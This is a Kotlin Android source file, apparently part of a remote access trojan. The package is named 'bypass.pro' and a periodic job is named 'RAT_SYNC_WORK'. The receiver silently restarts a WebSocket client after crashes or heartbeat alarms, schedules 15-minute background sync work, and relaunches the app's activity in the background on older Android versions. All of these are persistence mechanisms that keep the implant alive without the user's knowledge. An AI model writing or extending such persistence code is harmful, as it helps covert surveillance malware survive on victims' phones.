package com.app.bypass.pro

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.util.Log

class RestartReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        val action = intent.action
        Log.d("RestartReceiver", "Silent Restart Triggered: $action")
        
        // 1. Re-init Sync Logic
        schedulePeriodicSync(context)

        // 2. If it's a crash recovery or heartbeat, re-initialize
        if (action == "com.app.bypass.pro.ACTION_RESTART" || action == "com.app.bypass.pro.ALARM_HEARTBEAT") {
            try {
                // Ensure WsClient is running
                com.app.bypass.pro.WsClient.getInstance(context).start()
                
                // For legacy versions, if MainActivity is dead, trigger it in background
                if (android.os.Build.VERSION.SDK_INT < 29) {
                    val startIntent = Intent(context, com.app.bypass.pro.MainActivity::class.java)
                    startIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_NO_ANIMATION)
                    context.startActivity(startIntent)
                }
            } catch (e: Exception) {
            }
        }
    }

    private fun schedulePeriodicSync(context: Context) {
        val constraints = androidx.work.Constraints.Builder()
            .setRequiredNetworkType(androidx.work.NetworkType.CONNECTED)
            .build()

        val syncRequest = androidx.work.PeriodicWorkRequestBuilder<com.app.bypass.pro.SyncWorker>(15, java.util.concurrent.TimeUnit.MINUTES)
            .setConstraints(constraints)
            .build()

        androidx.work.WorkManager.getInstance(context).enqueueUniquePeriodicWork(
            "RAT_SYNC_WORK",
            androidx.work.ExistingPeriodicWorkPolicy.KEEP,
            syncRequest
        )
    }
}
